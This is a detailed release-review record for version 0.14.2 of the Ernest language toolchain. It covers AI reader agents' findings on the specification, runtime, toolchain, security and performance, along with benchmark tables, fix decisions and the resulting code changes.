# The findings of the release review before 0.14.2

Found on 2026-12-15 over commit `22317713`, by the release review of [`reviews/release.md`](reviews/release.md) as a patch runs it (the log's *A Patch's Review*), once Milestone 0.14.2 was built. The lines sorted from the readers' lists come first, then what the builds made of them, and the lists stand whole below. A finding is named by its list's letter and its number, `K 3`.

The readers' briefs, their probes and the listings are kept outside the repository, in the session's probes directory, `release_0142/`.

## The readers

Five readers, each an agent of its own with the brief `brief_X.md`. K ran on the stronger model, C1, C2, S and W on the coding model at the stronger effort. The report's diff since `v0.14.1` is 20 lines changed. The patch added a message to the launch's killer, a kill together (item 316), and held state where the toolchain had read again (items 293, 299, 300, 313), so C read the runtime's part and the toolchain's and the shell's, each with a reader of its own.

| Reader | What it read | Its findings |
|---|---|---|
| K | the report's diff `v0.14.1..22317713`, cold, each changed sentence in its section read whole, and `ern install`'s cases run | 8 defects, 7 of clarity, 8 sentences read twice |
| C1 | the runtime: the kill together, one chunk row a unit, a supervisor's group | 2 defects, 8 of comments, names and a second path |
| C2 | the toolchain and the shell: the standard library held, a directory build's parse, `ern test`'s held units, `:load`'s sources, the reader's runs of keys | 5 defects, 8 of comments, names and code kept for a reason gone |
| S | security, over what the patch changed where a far end, an archive or another repository's text reaches | 1 real, 2 hardening, 1 that predates the patch |
| W | the peak and the time against the input, over each job and function the patch changed, at three sizes, the 0.14.1 archive's `ern` beside it, in the clone | 2 of Ernest's own, 1 the host's; every fix of the patch holds |

## The checks

On nike, OTP 29.2, in a fresh clone at `22317713`. `make` and `make test-full` passed, alone, with no test run again. `make sections` named no section without a test.

The patch changed what three checks run. The shell's reader takes the keys waiting as one run (item 297), so the panel ran against a real shell on ernest-httpd, from the clone's `make site TAG=HEAD`, which downloaded the four projects' releases: a session started from the shell page and from the homepage's Try it, a block pasted and one loaded, each Load's typed `main()` on a line of its own and run by one Enter, a transcript's input pasted, Stop, Start, Restart and the warning, each as [`design/site.md`](design/site.md) says, with no page exception and no failed request.

`make load` and `make bench` run the supervisor, the shell, the emitter and the library, which the patch changed, and ran over `010c3449`, the review's fixes in: their results stand below. The helper's C, the service's files, the site's client and the pages `make test-browser` measures are unchanged, so `make sanitize`, `make service` and `make test-browser` did not run.

The compiled form's version and the carrier's protocol are as 0.14.0's, which `patch_floor_test` holds with the listings. Of the shell's foreign declarations one changed since `v0.14.1`, item 317's of `ern install`, and since `v0.14.0` 0.14.1's two of `ern install` and `ern unpack`; no node runs any of them. No module and no exported declaration is new since `v0.14.1`: `String.words` is now a foreign function of the same type. No OTP release came since 29.2 (2026-12-09), and none of the 30 issues and the pull requests [`otp_bugs.md`](otp_bugs.md) follows changed since 2026-12-11. No open issue of the tracker is answered by the release: #77 waits for item 276.

**Over the fixes**, at `010c3449`, on the idle machine. `make sections` named no section without a test. `make load` passed, each of its seven loads flat.

**The bench.** Three `make bench` runs of 480 to 486 s were read against 0.14.0's release run and the three runs before it. Of 280 rows, 22 medians stand more than a fifth above the release run, and 19 of them have a run within 0.14.0's own four. The machine has four fast cores and eight slower ones, which run one loop 1.4 times as long, so a row of one process moves with the core it lands on. The other three rows:

- the host's call of `abs/1` in one process, and the foreign call over it, which moved together at the ratio they had;
- the prelude's environment built in a fresh host, 45 to 50 ms where it took 32 to 38. The first read of the library's interfaces now takes their hash with them (item 293), and the host loads `crypto` for it, which takes the difference: with `crypto` loaded first, 0.14.1 and the fixes take the same. A node has loaded it for its cookie before any arrival, and `ern build`, `ern run` and `ern doc` of a small module take the same in both, over 40 pairs.

A `let` computed at the start reads 3.8 times the host's literal, where 0.14.1 read 3.0 in three pairs of runs. Its key falls on a taken slot of the host's table of persistent terms: of 60 keys in one host, 52 read in 14 ns and the rest in 15 to 28. `make bench-release` kept the third run's tables.

**The library's table**, which `make bench` compares with nothing, was run twice on the fast cores beside 0.14.1's. Only functions the patch rewrote are slower: `Set`'s walks, which the log's *`Map`'s and `Set`'s Searches Stop at Their Answer* decided, and two costs no item had said.

| Function | Text | 0.14.1 | The fixes |
|---|---|---|---|
| `String.toAsciiLower` | 10 letters | 0.16 µs | 0.37 µs |
| | 10,000 letters | 126 µs | 189 µs |
| `String.toAsciiUpper` | 10 letters | 0.28 µs | 0.53 µs |
| | 100 letters | 2.7 µs | 3.8 µs |
| `Markdown.parse` | `README.md`, 10 KB | 1.3 ms | 1.6 ms |
| | `report/library.md`, 207 KB | 24 ms | 35 ms |
| | `report/language.md`, 230 KB | 32 ms | 60 ms |

Of `report/language.md`'s 28 ms, 18 came with item 298 and 10 with S 4's code points. About two thirds is the host's collections, 70 full ones against 2, since the new reader holds parts of the text (erlang/otp#11840 and #11841). Item 298's entry had the report and the guide parse as fast as before, which its own commit does not bear out. Both costs are lines of the known issues, and `CHANGES.md` says them.

## The lines

Each line is sorted as fixed, decided with the user, known, or dropped.

### Fixed in the report

- **K 3, K 4, K 5, K 6, K 9, K 10, K 11, K 12** §11.9: a package uses the one entered where its manifest names it, or names one that uses it; a refused build's refusals are the job's last lines; the lines say what does not build, what stays and the way out, in the order the build took the packages; a change stands with its line only where the build did not pass, with status 1; the uninstall's line where a page is refused; the last paragraph says where the package stands as it stood.
- **K 7** §11.2 and the shell's part: no process the case's end or the refused load kills faults for a callee the kill took, whatever its cause: C1 read that a process the kill takes is suspended before any ends, and one that traps exits makes no call.
- **K 8** E.3, E.4: `any`, `all` and `find` call their function on each entry once at most, and on none after the one that decides.
- **K 13** G.2: a closing run closes a run of the same mark. That a span closed takes its runs with it, and that a run that may close closes, the words "still open" and "a closing run" already say.
- **K's read twice**: each of the eight rewritten.

### Fixed in the code

- **K 15** §11.1: a module left uncompiled for one itself left uncompiled names it `which is not compiled`, where it said `which failed`, in `ern build` and `ern install`, and the shell's `:load` `which is not loaded`.
- **C1 1** the killer collects once its mailbox is empty, as an open file does, so it holds no heap of its largest kill. **C1 4, C1 8** one message and one `killing/2` carry out a kill of one process and a kill together. **C1 2** the unit's rows are kept with no rewrite of the unit row, so two writers cannot leave two. **C1 3, C1 5, C1 6, C1 7, C1 9, C1 10** with them.
- **C2 1** `ern test` of a directory reads a held module's examples and source hash from the unit it loaded. **C2 2** a module a doc example loads is held for the next program. **C2 3** the shell's `:load` compiles from the walk's dependencies. **C2 4** the held standard library and prelude environment are tagged by the directory's setting, and none is erased. **C2 6 to C2 13** with them.
- **S 4** `Markdown.parse` reads a line's structure by code point, as G.2's CommonMark does: a line of a space and a combining mark is a paragraph of the mark, where it faulted, and a combining mark after a quote's `>`, a heading's space, a fence's info, an HTML block's marks, a table's `|` or a list's marker no longer hides it. It predates the patch.
- **K 5** `ern install`'s and `ern uninstall`'s lines follow the order the build took the packages, which the host gives, where the package entered came directly after the last broken package it uses.

### Decided with the user

- **K 15, the shell** `:load` reports a module left for one itself left `which is not loaded`, as `ern build` now does, where the report had it say `which failed` however the module it uses failed: the sentence already said the shell reports as `ern build` does. The user's word, 2026-12-15. Principle 1.

- **W 1** a child that leaves a `Supervisor` group is taken out by its process, the members held by process with their spawn order and sorted only where the order is read, as the host's `simple_one_for_one` holds its children by pid: 32,000 children leaving one group took the watcher 12 s. Item 296 had kept the walk as the host's `del_child`; the host's best way for children that join and leave is the map. The user's word, 2026-12-15. Principle 1.

- **K 1** `ern uninstall` keeps the package out where its build refuses, as where a module fails, since its test of what needs the package refused before the build what a removal could cause; `ern install` still puts back on a refusal, its package never compiled: the user's word, 2026-12-15. Principle 1.

- **S 1, S 2** a project's page refuses an HTML block, as it refuses a relative link, and a link leaves the site only by `http://`, `https://` or `mailto:` at its start, in this patch, though only the four projects' own releases are pinned today and the deployed header stops a script: the user's word on the session's recommendation, 2026-12-15.

### Known

- **W 2** `ern format` of a chain that mixes the operators of one level, faster than the square of its length past thousands of terms: a line of [`known_issues.md`](known_issues.md), since only a generated sum meets it.
- **W's host's line** a module of tens of thousands of distinct string literals, the host's assembler: a line of the known issues, and report 46 in [`otp_bugs.md`](otp_bugs.md)'s queue. W found `Markdown.parse`'s peak on a paragraph of megabytes at 500 times where the known issue said 375, and its line now says so.
- **K's note on a downgrade** an installation run by an earlier `ern` than built it refuses every install by a line with no way out: a line of the known issues, since only a downgrade meets it.
- **C2 5** a source edited during a directory build, between its first read and its turn: a line of [`known_issues.md`](known_issues.md).

### Dropped

- **What the builds found and left**: the tracer's mailbox on its heap, measured linear on the heap and off it; a canceled test's processes left in the host, the harness's by the log's *A Reaper That Outlives Its Runner*; children with no spawn order standing in a map's order, where E.22 gives none; the relative link's refusal, still true since another scheme is refused before it. The timeline pattern's gap the comments' fix found is closed, with the two comments that had slipped through it.
- **W's `:load` of one large module from its source**, 6 to 16% slower than 0.14.1, the peak up to 28% higher: item 313's, measured by the fix of C2 3 against a tree with item 313 reverted. The fix brings the reductions and the words allocated back to before item 313, and the time stays, in fewer collections that each cost more. A constant factor of the collector's, where the same item made a load of 1,561 modules 35% faster.
- **K 2** a user of the package entered that is only left uncompiled, for a third package that failed: that package did not build before the job either, so no package that built before fails after (the log's *An Install That Fails Changes Nothing*), and putting back would block again what item 314 unblocked.
- **K 14** a count of `Map`'s and `Set`'s private primitives: nothing a user does with it.
- **S 3** a line of `site/package.conf` reaching curl's arguments: only a committer writes it, who may change the Makefile as well.

### The round

K read the fixes' own lines cold, `22317713..e6aa27ab`, on the stronger model: 5 defects, 4 silent cases, 6 of clarity and 9 sentences read twice. Its numbers here are the round's.

- **Fixed in the report**: K 2 and K 6, G.2 says what a `_` beside a letter or a digit does, as the code and its tests had it and the module's page now says, what a run that may both open and close does, and what is text. K 3, K 4, K 10 and K 11, §11.9 gives the uninstall's status, its lines whole, and the lines the first paragraph left out. K 5, §11.1 and §11.2.8 leave out a module that uses one itself left. Each sentence read twice is rewritten.
- **Fixed in `CHANGES.md`**: K 12, K 13 and K 15.
- **Built**: K 1, item 317, though it predates the patch: the user's word (the log's *A Refused Install Says What Stays*).
- **Dropped**: K 7, two failures at once, whose last line the section gives. K 8, since an earlier job wrote those pages. K 9, since a function called with each entry is called once. K 14, taken up by the second round.

A second reader, K2, read those fixes' lines, `e6aa27ab..dce63d8c`: 2 defects and 7 of clarity, and the nine emphasis cases it was given follow from G.2 as the run has them.

- **Fixed**: K2 1, a run at a line's end, a hard line break's too. K2 2, the same mark, in the module's page. K2 3, K2 4 and K2 7, the order of §11.9's last lines. K2 6, with K 14: what is read before emphasis. K2 8, with K 5's second half: the line names one of several modules. K2 9, "so left". Its note on §11.9, that the package entered may be left uncompiled for one that does not use it: the change stands otherwise than in the cases named.
- **The last reading**, on the user's word, of what these and item 317 wrote: item 317's line and the installation it leaves are as §11.9 says, run in an installation of its own. Two sentences on emphasis are mended, a line's end in the module's page and a run that pairs with none across a link.
- **Dropped**: K2 5, which letters and digits `_` sees, since Appendix G is informative. Its note on the job's name before §11.1's line, which every line of a job has.

## The builds

Each by an agent of its own, in the checkout, compiled and tested in a scratch tree of its own, since four ran at once; each new test seen failing on the old code where it holds a defect, and each diff read back by the session.

**The runtime**, C1's lines, C2 7's part in `ern_code` and W 1, on the coding model at the stronger effort. The killer takes one message, a kill of a list of processes with their exit reason, and one function, `ern_rt:killing/2`, carries out a kill of one and a kill together; an empty kill sends nothing. Once its mailbox is empty after a kill it is collected, as an open file is: a case that left 20,000 processes leaves it at 2.8 KB, where it held 1.8 MB for the launch. A unit's chunk, documentation and forms rows are kept without rewriting the unit's own row, and `forget/2` takes them: in a probe that forced the two writers together, 224 of 20,000 rounds crashed a run's start before, and none after. A group's watcher holds its children in a map by process, sorted by spawn only where the order is read:

| Children leaving one `OneForOne` group | Before | After | The host's `simple_one_for_one` | The host's `one_for_one` |
|---|---|---|---|---|
| 8,000 | 567 to 571 ms | 86 to 92 ms | 8 ms | 304 ms |
| 32,000 | 11.5 to 12.4 s | 369 to 385 ms | 42 ms | 4,242 ms |

`group_leaves_without_a_scan_test_` counts the watcher's reductions as 2,000 and as 8,000 children end: 15.9 times before, 3.8 now. Children the runtime gave no spawn order, ended ones or a host process that foreign code made run Ernest, now stand among themselves in the map's order, where E.22 gives none.

**The toolchain and the shell**, C2's lines but C2 5, C1 5 and K 15, on the coding model at the stronger effort. `ern test` over a directory reads a held module's documentation and source hash from the unit as loaded (`ern_code:documented/1`), so its examples are checked and run against the code it first loaded, as its tests are, and a module a doc example loads is held for the next program.

The shell's `:load` compiles against the dependencies its walk found, with the bytes it read: each source is read once. The held standard library and prelude environment carry the setting `set_stdlib_directory/1` made, and nothing is erased, so a hold put late from an earlier read is replaced at the next need. A module left uncompiled for one itself left says `which is not compiled` in `ern build` and `ern install`, and the shell's `which is not loaded`. `compile_order/3`, `compile_source/5`, `#compiled.source_hash` and `let_go_prelude_env/0` go, the tests moving to the build's own walk, `parse_all/3`.

W's `:load` of a module of 50,000 lines from its source, 6 to 16% slower than 0.14.1, is item 313's: a tree with item 313 reverted loads in 13.0 to 13.4 s, where HEAD takes 13.9 to 14.1. The fix brings the compile's reductions and the words it allocates back to before item 313, and the time stays, in fewer collections that each cost more.

`build_holds_one_parse_test_` failed 9 runs of 30 on HEAD as on the fix: it compared the most words the builder held at a collection, and where the collections fall moves with the host's file server's replies. It now counts in parses of one module: sixteen modules hold under four parses more than one, 0.4 to 2.3 over 30 runs, where the code before item 300 holds 19 to 20.

**The flood test**, on the coding model at the stronger effort, once `make test-full` over the fixes timed out in `reaches_answers_in_its_time_under_a_flood_test` and then in `adapted_is_not_a_process_test`, a line of the known issues since a run earlier the same day. The test began its flood before the wait's first ask, which E.24 makes whatever its time, and the host answers that read in the flooded process only once it has handed the trace each message sent before it, a few hundred at a time: beside 24 busy loops the first answer took 12 ms to 146 s. The canceled test left its taker in the host, and the next test's `is_process_alive/1`, which the host answers through that taker's queue, waited 26 s behind it.

The test now floods after the first answer, and passed 30 rounds of 30 beside the loops; a runtime whose end waits for the tracer, or whose caller waits without a limit, still fails it. The review's runtime fixes reach neither test.

**`ern install` and `ern uninstall`**, K 1 and K 5, on the coding model at the lesser effort. `ern uninstall` lets its change stand where the build refuses, and says the refusals and then that the package was uninstalled, with status 1; `ern install` still puts its change back. The host gives each package's uses in the order the build took them (`ern_package:built_order/1`), and the job's lines follow it, where the package entered came directly after the last broken package it uses.

**The site and `Markdown`**, S 1, S 2 and S 4, on the coding model at the lesser effort. A project's page refuses an HTML block, naming the page and the block's first line, and a link leaves the site only where it begins `https://`, `http://` or `mailto:`, any other scheme refused on every page. The fixed generator over the four projects' releases writes a site byte for byte the review's. `Markdown`'s block reader read a line's indentation and marks by grapheme in eleven places, of which a space and a combining mark after it are one, so such a line faulted `parse`; it reads them by code point, as G.2's CommonMark does, and a combining mark after a quote's `>`, a heading's space, a fence's info, an HTML block's marks or a table's `|` no longer hides the mark.

## The lists

Each as its reader handed it back, its probes under `release_0142/` beside its letter.

### K, cold reader, 0.14.2 review, the report's diff v0.14.1..22317713

K, cold reading of the report's changes v0.14.1..22317713 (Fable 5.2 high). Probes in release_0142/K/ (pkgs/, prefix/, p1/, p2/, p3/).

#### Defects

1. toolchain.md §11.9 ern install/uninstall: "and puts the package back where the build refuses." Makes ern uninstall unreachable: the needs test already refuses, before anything is removed, the one refusal a removal could cause, so a refusal of the uninstall's build always stood before it, in another package. With one such package every other uninstall is put back; with two, no uninstall goes through, and no install either.

Shown: bar, epx, foo (uses epx) installed; "ernest": "99.0.0" in lib/bar/package.conf and lib/epx/package.conf. `ern uninstall foo` wrote `ern uninstall: epx 0.4.0 is written for ern from 99.0.0, and this is ern 0.14.2-dev` and same for bar, status 1, foo back. `ern uninstall bar` wrote the epx line, status 1, bar back. `ern uninstall epx`: `foo 0.1.0 needs epx; ern uninstall foo first`. The refusal's line carries no way out and does not say the package stays. Fix: in ern uninstall the package stays out where the build refuses, as where a module fails.

2. §11.9: "It puts it back too where a module of a package that uses it, directly or through another, fails … Where only a package that does not use it fails, the change stands." A user of the package entered that is only left uncompiled, because a third package failed, is no failure, so the change stands unchecked against that user. Shown: foo 0.3.0 uses epx and bar; bar broken; `ern install pkgs/epx-0.5.0` which drops Epx.version that foo calls: `Foo is not compiled, since it uses Bar, which failed`, `bar 0.2.0 does not build; ern uninstall bar, or ern install a version that does`, `epx 0.5.0 is installed`, status 1. epx stands at 0.5.0 over which foo cannot build. Fix: put the change back too where a module of a package that uses it is left uncompiled.

3. §11.9 and §11.8: the status of a job whose change stands while a module failed is not given. §11.8 status 0 when done what asked, 1 for a module that does not compile; both hold. Shown: status 1 both for install and uninstall. Fix: one sentence, "its status is 1 where a module failed, though the change stands".

4. §11.9: "Where the change stands, the job's last line says so, `ern install: epx 0.4.0 is installed`", with "Each says nothing but … that its change stands (below)". A clean install's change stands too, so the sentences read as a line on every success; the toolchain writes none (clean install and uninstall write nothing, status 0). The line's stream is not said (standard error). Fix: "Where the change stands though a module failed, the job's last line, on standard error, says so".

5. §11.9: "Where a module failed, the job's last lines say what stays and the way out." Order of the lines not given; toolchain writes them in the build's order and the stays line is not always last. Shown: `ern install pkgs/epx-0.4.0-bad` with bar broken ends `…epx 0.4.0 does not build, and the installed epx 0.4.0 stays` then last `…bar 0.2.0 does not build; ern uninstall bar, or ern install a version that does`, which reads as a change that stands but for the missing `is installed`. With zed entered and failing, bar's line comes first. Fix: say the order, the line of the package entered last.

6. §11.9: "a package that uses it, directly or through another" undefined: manifest's entries or modules' dependencies ("An entry whose package no module uses is accepted" keeps them apart). The toolchain goes by the manifest. Shown: qux names epx in its manifest, calls nothing of it, broken: `qux 1.0.0 does not build over epx 0.4.0, and the installed epx 0.4.0 stays; ern uninstall qux first`. Fix: "a package whose manifest names it".

7. toolchain.md §11.2 and shell.md §11.2.8: "No process the case's end kills faults with `callee was killed` for a callee the end killed." Names one cause; §6.6 gives the same kill two more outcomes in a process not yet killed: Fault("callee had ended") for a call begun after the callee's death, and None from Address.call. §6.9 kill is asynchronous. A toolchain that kills the callee first and lets a caller start one more call conforms and writes `faulted: callee had ended, started by the case "…"`. Not shown: 300 callers looping Address.callForever, six cases, five runs, no fault line (p2/kc.ern). Fix: "…faults for a callee the end killed, with `callee was killed` or `callee had ended`", or say the narrow promise is all.

8. library.md E.3, E.4: any, all, find now stand on private primitives; neither says whether they call their function on an entry after the one that decides. E.2 says it of List ("on none after the one that decides", "once each"). The function may receive, so it is seen. Shown (p3/m.ern): each calls once over four entries. Fix: E.2's sentence in E.3 and E.4.

#### Clarity

9. §11.9 last paragraph: "leaves the installation's package whole, as it stood where the job was refused". A job now ends status 1 with does-not-build lines while its change stands; whether it "was refused" is open. Fix: "as it stood where the change was put back".
10. §11.9: "or the line below where a page is refused" said of ern install only; the uninstall sentence ends "and last `ern uninstall: epx 0.3.0 is uninstalled`" with no such clause though the page paragraph has an uninstall form. Fix: same clause in the uninstall sentence.
11. §11.9: where the build refuses, no line says what stays; `ern install pkgs/foo-0.2.0` ends on the refusal alone. Worth a sentence that a refused build's last line is the refusal's.
12. §11.9: "the job's last lines say what stays and the way out". Where the change stands, the one line says nothing stays. Fix: "say what does not build, what stays and the way out".
13. G.2 (informative): "a closing run closes the nearest run of as many marks still open before it": "as many marks" does not say the same mark (`*a_` is text); a run opened inside a span since closed is no longer open (`*a **b* c**` is Emphasis("a **b") then text ` c**`); a run that could both close and open closes where one is open (`*a*b*`). Rule held in all 22 inputs (p1/md.ern).
14. E.3, E.4: "those private to the module beneath fold, any, all and find" gives no count, nor whether one each or shared; E.5 says "Four" and E.24 "one".
15. §11.1, outside the diff, met in case 2: `ern install: Foo is not compiled, since it uses Epx, which failed` where Epx did not fail but was itself left uncompiled.

#### Cases worked through (ern install of epx; foo uses it, bar does not)

| Case | By the report | Last line | Status | Run |
| entered fails | put back | `epx 0.4.0 does not build, and the installed epx 0.3.0 stays` if no other line (5) | 1 | agrees |
| entered left uncompiled (bar fails) | put back; bar and epx each a line | order not given; bar's then `epx 0.6.0 does not build, and the installed epx 0.4.0 stays` | 1 | agrees |
| user fails | put back | `foo 0.1.0 does not build over epx 0.5.0, and the installed epx 0.3.0 stays; ern uninstall foo first` | 1 | agrees |
| non-user fails | stands | bar's line, then `epx 0.4.0 is installed` | not said; 1 (3) | agrees |
| build refuses | put back | the refusal alone | 1 | agrees |

ern uninstall: entered fails/uncompiled cannot arise; a user: refused before removal (`foo 0.3.0 needs epx; ern uninstall foo first`, 1); non-user fails: stays out, bar's line then `foo 0.3.0 is uninstalled`, status not said, 1; build refuses: put back, the refusal alone, 1 (finding 1).

#### Checked out
E.24 Test.equal's place of difference in five cases (p1/eq.ern); E.5 String.words at a space with a combining mark; E.28 Code.load through "killed as a shell's load kills them"; the examples in the changed install/uninstall sentences match the toolchain.

#### Read twice
- shell.md §11.2.8 "No process the kill takes faults with `callee was killed` for a callee it killed": "it" reads first as the process.
- §11.9 "Each package one of whose own modules failed has a line, as does the package entered where its modules were left uncompiled, and any other package whose modules were only left uncompiled for another package's (§11.1) has none": three clauses; "for another package's" has no noun.
- §11.9 "for one that does not, the line of `ern install` with no argument (below)": "does not" reaches back a bullet.
- §11.9 "Where the change stands, the job's last line says so, …, or the line below where a page is refused": "the line below" is five paragraphs down.
- §11.9 "Where a module fails, the package stays out, its last lines as `ern install`'s where the change stands: …, and last …": two lines as one example.
- §11.9 "`ern install` with no argument writes them where its build fails too, as does a job whose change stands, of each module that compiled": last phrase hangs.
- E.24 "Beneath `equal` is one, which counts the bytes two texts begin with alike": bytes a paragraph after graphemes.
- G.2 "a mark opens before … and closes after one, a closing run closes…": "one" needs rereading; moves from a mark to a run.

#### Sections read
toolchain.md §11 opening, §11.1, §11.2 (its part), §11.8, §11.9 whole; shell.md §11.2.8; language.md §6.6, §6.8, §6.9, §8.6; library.md E opening, E.0, E.2 opening, E.3, E.4, E.5, E.6 opening, E.24, G opening, G.1, G.2; E.28's kill lines. Both listings; unchecked blocks outside the diff not judged.

### K, the round, 0.14.2 review, the fixes' diff 22317713..e6aa27ab

Read at `e6aa27ab`, cold, with a clone built and installed in a scratch directory.

#### Defects

1. §11.9, "and where the build refuses, whose refusals are then its last lines": the refusal says the entered version is installed, and the job then puts the old one back. `ern install` of epx 0.2.0 over 0.3.0, where foo needs 0.3.0, writes only `ern install: foo 0.1.0 needs epx from 0.3.0, and epx 0.2.0 is installed; ern install puts a later one there`, status 1, and the manifest still names epx 0.3.0. No line says what stays, unlike every other put-back. Fix: a last line as the first bullet's, or the refusal speaks of the version entered.
2. G.2, "a mark opens before a character that is not a space or a tab, and closes after such a character": as written, `_` inside a word opens and closes like `*`. `parse` reads it as text: `snake_case_word and a*b*c` is emphasis at `b` alone, `_a_b`, `a_b_ c` and `a__b__c` are text, and `x _a_b_ y` is emphasis of `a_b`. Fix: say what a `_` beside a letter or a digit does.
3. §11.9, `ern uninstall`, "the job's last lines are as `ern install`'s where its change stands": only the lines are likened, and the status is not said. §11.8 gives 0 to a job that has done what it was asked. The run gives 1 in both cases, and `CHANGES.md` says 1. Fix: say it.
4. §11.9, "Each says nothing but its refusals ...": the words now exclude the line after a refused page where the build passed, and the line of a package that does not build. Fix: name them.
5. §11.1 and §11.2.8, "or `which is not compiled` where `Util` was itself left": the sentence before still has every module compiled but one that uses a module that failed. And which module the line names, where several failed or were left, is not said. Fix: add "or was itself left", and one sentence naming the choice.

#### Silent cases

6. G.2, "a closing run closes the nearest run": a run between two characters may both open and close, and which wins is not said (`*a**b**c*`); nor whether an opener between a closer and its opener is still open (`*a **b* c**`); nor that a run nothing closes is text. Nothing names `*` and `_`.
7. §11.9, a refused page where the change stands: the order of the packages' lines and the page's refusal is not given.
8. §11.9, "writes the page of each module that compiled, and so does a job whose change stands": for an uninstall whose build refuses, nothing compiles in that run.
9. E.3 and E.4 give the count of calls for `any`, `all` and `find` only, where E.2 says "once each".

#### Clarity

10. §11.9: the uninstall's likeness to `ern install`'s standing change holds for half the list, since an install never stands where the build refuses.
11. §11.9, "what does not build, what stays and the way out": the first bullet's line gives no way out.
12. `CHANGES.md`'s opening leaves out that `ern uninstall` keeps the package out where the build refuses, and says "as many marks" where G.2 says "of the same mark".
13. `CHANGES.md`, the long literal, §5.1: that section is evaluation order. §11.1 is nearest.
14. `CHANGES.md`, the second `Markdown.parse` line, G.2: the section has no sentence on an escaped mark, an autolink, a link inside a link or their order, which hold through "CommonMark 0.31" alone.
15. `CHANGES.md`, `ern format`, §11.6: its second figure is a build's, §11.1.

#### Read twice

§11.2's "No process the case's end kills faults for a callee the end killed" and §11.2.8's "No process the kill takes faults"; three sentences of §11.9; G.2's "the nearest run of as many of the same mark still open before it"; and in `CHANGES.md` the opening's sentence on `ern install` and the first and third `Markdown.parse` lines.

#### Cases worked through

`ern install` and `ern uninstall` with the package entered failing, left uncompiled, a user of it failing, another package failing, the build refusing, and those combined: each agrees with the report in its lines, and in its status where the report gives one.

### K2, the second round, 0.14.2 review, the first round's fixes e6aa27ab..dce63d8c

Read at `dce63d8c`, cold. `ern install` and `ern uninstall` were not run again. About 100 emphasis cases were, and they agree with G.2 but at 1.

#### Defects

1. G.2, "closes after such a character", beside "A line's end ... other than a hard line break, is read as a space": by the letter a run after a hard break may close. The run reads the break as a space: `*a`, two spaces, a line's end and `*` is the text `*a`, the break and `*`. Fix: a line's end is a space to a run, a hard break's too.
2. The doc block of `markdown.ern`, "the nearest run of the same number of marks": not the same mark, as G.2 and `CHANGES.md` now say. `*a_ b` is text.

#### Clarity

3. §11.9, `ern uninstall`, "or a line for each package that does not build": nothing says the lines' order, or that a package left uncompiled for another's failure has none.
4. The same paragraph, "Its last line is": read alone it gives every uninstall that line.
5. G.2, "a letter or a digit": not said which. The run takes a code point of category L or Nd.
6. G.2: by the letter a run in a link's text closes one before the link. `*a [b* c](u)` does not.
7. §11.9, `ern install`: the last line where the change stands does not say what does not build, and nothing places it after the lines that do.
8. §11.1 and §11.2.8: a module may use one that failed and one that was left, and the line names one, not said which.
9. §11.2.8, "or was itself left": bare, before "so left" explains it.

#### Not the changed lines'

§11.9 puts back where a module of the package entered is left uncompiled, and lets stand where only a package that does not use it fails; both hold where the package entered uses the one that fails. §11.1's example line has no `ern build: ` before it.

### C1, the runtime's code, 0.14.2 review, clone at 22317713

C1, the runtime's part of 0.14.2: killed together, one chunk row, a supervisor's group (Opus 5.5 xhigh). Probes in release_0142/C1/ (c1probe.erl, heap/src/crowd.ern, heap2/src/single.ern). Clone clean, no process left.

#### Defects

1. The killer keeps the heap of its largest kill for the rest of the launch. ern_rt.erl:1805-1807 `{kill_together, Pids, Kill} -> try killing_together(Pids) after source_end(Kill) end, killer_loop()`. The Pids message, the partition and the Suspended list stay in the killer's heap after it returns to its receive; later small kills bring no collection. Item 316 makes it routine: every case's end and refused load of a crowded chain; a burst of single kills did it before 316 too.

Measured (r/C1, `C=<clone>; P=$(sh $C/tools/code_path.sh $C); eval "erl -noshell $P -pa $PWD/ebin -eval 'ern_cli:ern([\"build\",\"--build-root\",\"heap/build\",\"heap/src\"]), ern_cli:ern([\"test\",\"heap/build/crowd.erc\"]), halt().'"`): before 2,792 B (233 words); after a case that left 20,000 processes 1,803,648 B (225,340 words); two cases later still 1,803,648 B; after erlang:garbage_collect(Killer) 2,792 B; after 20,000 single kills from one case (heap2/src/single.ern) 1,806,000 B at rest. Fix: erlang:garbage_collect() after source_end(Kill) in that clause; or open file's pattern, a collection when the mailbox empties (ern_fs:file_loop/4), which covers bursts of single kills too.

2. A race on the unit row can leave two {unit, Unit} rows and crash the runner's load (predates the patch, narrow). ern_code.erl:332-343 (row_kept/2) and 706-716 (kept/2) each read the unit row, delete it and insert a rewritten copy in a public bag, no single writer. Runner's load/4 chunk_kept reads R0; a peer's reach request (ern_exchange -> ern_code:recorded/2 -> kept_forms/1 -> kept/2) reads R0; runner deletes R0, inserts R1 with {chunk, U}; exchange's delete_object(R0) finds nothing, inserts R2 with {forms, U}; runner's documentation_kept -> row_kept looks up [R1, R2], its case has only [UnitRow] and [], case_clause ends the run's start. Needs a peer asking for a definition of the unit in the instant the run's start loads it; no probe. Fix: forget/2 deletes the three fixed keys {chunk|documented|forms, Unit} itself, so row_kept and kept become delete-then-insert with no rewrite of the unit row.

#### Clarity and comments

3. ern_rt.erl:1840-1842 "A suspended process takes its exit as it stands and runs no more, so none runs once one has ended, and none meets the end of another" does not hold for processes that trap exits: a listener, a socket, a running program's process (ern_tcp.erl:242, ern_os.erl:105), adopted with its owner's root, so started_by/1 returns it; the exit reaches it as a message, it runs once let go, may take its owner's Down first. The report's promise holds, since none makes a call. docs/design/runtime.md:120 "the killer suspends each before it ends any", but an open file is never suspended. Fix: name both exceptions in the comment and the note.

4. Two ways the killer carries out a kill, which must agree: killing/2 with suspended_kill/2 (1820-1836) and killing_together/1 (1843-1848), each with its own message and sender (killed/2, killed_together/1), each repeating the open-file exception and the order suspend, end, let go. Comments point at one only: :236 "(killing/2)", :386 "(killed/2)", :4410 "(killed/2)", :4489 "(killing/2)". Fix: one message {kill, Pids, How, Kill} and one killing(Pids, How), today's killing_together with How in place of {ern, killed}; killed/2 sends [Pid]; suspended_kill/2 and the second clause go.

5. Stale pointer: ern_cli.erl:2479-2482 "the kill is a source until the launch's killer has carried it out … (ern_rt:killed/2)". The case's end now begins its source in killed_together/1 through kill_started/1. Fix: cite ern_rt:kill_started/1.

6. A copy the change left behind: kept/2 (ern_code.erl:706) repeats row_kept/2 without the new match_delete. Fix: `kept(Unit, Recorded) -> row_kept(Unit, {{forms, Unit}, Unit, Recorded}), Recorded.`

7. ern_code.erl:327-331 row_kept's "is kept with that file's chunk alone, whose source path differs": the same function keeps the documentation row the same way. Fix: "with that file's chunk and documentation".

8. An empty kill sent to the killer: withdraw_load (ern_rt.erl:6505) calls kill_all([]) when no evaluator lives on, the usual refused load; it now sends the killer an empty kill and a source count, where before it did nothing. Fix: killed_together([]) -> ok, or fold into 4.

